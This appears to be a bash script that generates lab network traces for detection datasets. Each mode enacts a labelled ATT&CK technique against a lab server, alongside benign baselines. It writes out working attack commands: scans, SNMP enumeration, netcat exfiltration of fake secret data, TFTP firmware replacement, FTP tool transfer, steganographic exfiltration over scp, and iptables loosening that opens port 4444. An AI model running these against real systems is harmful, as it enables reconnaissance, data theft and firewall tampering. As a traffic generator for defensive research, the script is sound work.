#!/bin/bash
# G4 generator: one MODE per trace. Victim (lab server) is 198.51.100.130; this host .140.
# Throwaway lab accounts only (labuser/labadmin:labpass, ftpuser:ftppass), valid only in the lab.
set -euo pipefail
V=${1:-198.51.100.130}; MODE=${2:?mode}
sleep 3
SSHO=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=no -o ConnectTimeout=10)
sshp() { sshpass -p labpass ssh "${SSHO[@]}" "$@"; }
case "$MODE" in
  # ---- T1018 Remote System Discovery (nmap 7.94SVN) -------------------------------------
  nmap-sweep)   nmap -n -sn 198.51.100.128/27 ;;                         # ARP host discovery of the /27
  nmap-scan)    nmap -n -Pn -sS -sV --version-light --top-ports 100 "$V" ;;  # SYN scan + service probes
  scan-benign)  for p in / /index.html /; do curl -s -o /dev/null -w '%{http_code}\n' "http://$V$p"; sleep 1; done
                dig +short @"$V" www.corp.invalid A
                curl -s -o /dev/null "http://$V:8080/" ;;
  # ---- T1602.001 SNMP MIB collection --------------------------------------------------
  snmp-enum)    python3 /lab/snmp_enum_reimpl.py "$V" 40 ;;              # Metasploit snmp_enum (reimpl.)
  snmp-nms)     for i in 1 2 3 4 5; do                                  # NMS poller: v2c, own community
                  snmpget -v2c -c lab-nms-ro -On "$V" 1.3.6.1.2.1.1.3.0 1.3.6.1.2.1.2.2.1.10.1 1.3.6.1.2.1.2.2.1.16.1; sleep 2; done ;;
  snmp-nms-public) for i in 1 2 3 4 5; do                               # NMS poller using v1 'public'
                  snmpget -v1 -c public -On "$V" 1.3.6.1.2.1.1.3.0 1.3.6.1.2.1.2.2.1.10.1; sleep 2; done ;;
  # ---- T1011 Exfiltration over TCP 8080 with netcat (netcat-openbsd 1.226) ---------------
  nc-exfil)     printf 'CONFIDENTIAL - lab-only fake data, issue #91 G4\n' > /tmp/secret.txt
                for i in $(seq 1 40); do echo "employee-$i,lab-user-$i@corp.invalid,salary=FAKE-$((i*1000))" >> /tmp/secret.txt; done
                nc -N "$V" 8080 < /tmp/secret.txt ;;
  http-8080)    for p in / /index.html /; do curl -s -o /dev/null -w '%{http_code}\n' "http://$V:8080$p"; sleep 1; done ;;
  # ---- T1542.005 TFTP boot image from a spoofed server (tftp-hpa 5.2) --------------------
  tftp-os-image)  cd /tmp && tftp -v "$V" -m binary -c get c2960x-universalk9-mz.152-7.E6.bin ;;
  tftp-os-upload) python3 -c "import sys; sys.stdout.buffer.write(b'LAB-INERT-OS-IMAGE MODIFIED upload - not a real firmware\n' + bytes(range(256))*64)" > /tmp/c2960x-universalk9-mz.152-7.E6.bin
                  cd /tmp && tftp -v "$V" -m binary -c put c2960x-universalk9-mz.152-7.E6.bin ;;
  tftp-config)  cd /tmp && tftp -v "$V" -m netascii -c get startup-config.txt ;;
  # ---- T1105 / T1570 FTP tool transfer (tnftp) ------------------------------------------
  ftp-c2-download) cd /tmp && ftp -n -v "$V" <<'EOF'
user operator x
binary
ls
get tool.exe
quit
EOF
                  test -s /tmp/tool.exe ;;
  ftp-lateral-upload) cp /dev/null /tmp/x; printf 'MZ' > /tmp/lateral_tool.exe; head -c 58 /dev/zero >> /tmp/lateral_tool.exe
                  printf '\0\0\0\0LAB-INERT-STUB: not an executable, issue #91 G4 lab\n' >> /tmp/lateral_tool.exe
                  cd /tmp && ftp -n -v "$V" <<'EOF'
user ftpuser ftppass
binary
cd files
put lateral_tool.exe
ls
quit
EOF
                  ;;
  ftp-lateral-download) cd /tmp && ftp -n -v "$V" <<'EOF'
user ftpuser ftppass
binary
cd files
get tool.exe
quit
EOF
                  test -s /tmp/tool.exe ;;
  ftp-benign)   cd /tmp && ftp -n -v "$V" <<'EOF'
user ftpuser ftppass
cd files
ls
get report-2025-q1.txt
put /etc/hostname notes-upload.txt
quit
EOF
                  ;;
  # ---- T1568.001 fast-flux DNS (BIND 9.18) ----------------------------------------------
  dns-fastflux) for i in $(seq 1 15); do dig +noall +answer @"$V" www.flux.invalid A; sleep 1; done ;;
  dns-benign)   for i in $(seq 1 5); do dig +noall +answer @"$V" www.corp.invalid A; dig +noall +answer @"$V" corp.invalid MX
                  dig +noall +answer @"$V" intranet.corp.invalid A; sleep 1; done ;;
  # ---- SSH techniques (OpenSSH 9.6p1 client) --------------------------------------------
  ssh-session)  sshp -tt labuser@"$V" <<'EOF'
id
hostname
uname -a
ls -la
cat /etc/os-release | head -2
exit
EOF
                  ;;
  scp-stego-jpg) python3 /lab/mkjpg.py /tmp/holiday.jpg
                printf 'lab-only fake secret: project=ORION budget=FAKE\n' > /tmp/secret.txt
                steghide embed -q -f -cf /tmp/holiday.jpg -ef /tmp/secret.txt -sf /tmp/IMG_2041.jpg -p labstego
                sshpass -p labpass scp "${SSHO[@]}" /tmp/IMG_2041.jpg labuser@"$V":/home/labuser/ ;;
  scp-benign)   python3 /lab/mkjpg.py /tmp/IMG_2040.jpg
                sshpass -p labpass scp "${SSHO[@]}" /tmp/IMG_2040.jpg labuser@"$V":/home/labuser/ ;;
  ssh-hw-addition) sshp labuser@"$V" 'id; hostname; uname -a; ls /media /mnt' ;;
  ssh-iptables-1) sshp labadmin@"$V" 'sudo /usr/sbin/iptables -P FORWARD ACCEPT; sudo /usr/sbin/iptables -P OUTPUT ACCEPT; sudo /usr/sbin/iptables -I OUTPUT 1 -d 0.0.0.0/0 -j ACCEPT; sudo /usr/sbin/iptables -t nat -A POSTROUTING -o eth0 -j MASQUERADE; sudo /usr/sbin/iptables-save' ;;
  ssh-iptables-2) # PTY-allocated session (-tt); commands as one line (sudo's own pty swallows heredoc input)
                timeout 120 sshpass -p labpass ssh "${SSHO[@]}" -tt labadmin@"$V" 'sudo /usr/sbin/iptables -L -n; sudo /usr/sbin/iptables -I FORWARD 1 -s 198.51.100.128/27 -j ACCEPT; sudo /usr/sbin/iptables -I OUTPUT 1 -p tcp --dport 443 -j ACCEPT; sudo /usr/sbin/iptables -I OUTPUT 1 -p tcp --dport 4444 -j ACCEPT; sudo /usr/sbin/iptables-save' ;;
  ssh-benign)   sshp -tt labuser@"$V" <<'EOF'
uptime
df -h /
ls
cat notes.txt
exit
EOF
                  ;;
  *) echo "unknown mode $MODE" >&2; exit 2 ;;
esac
echo "mode $MODE done"
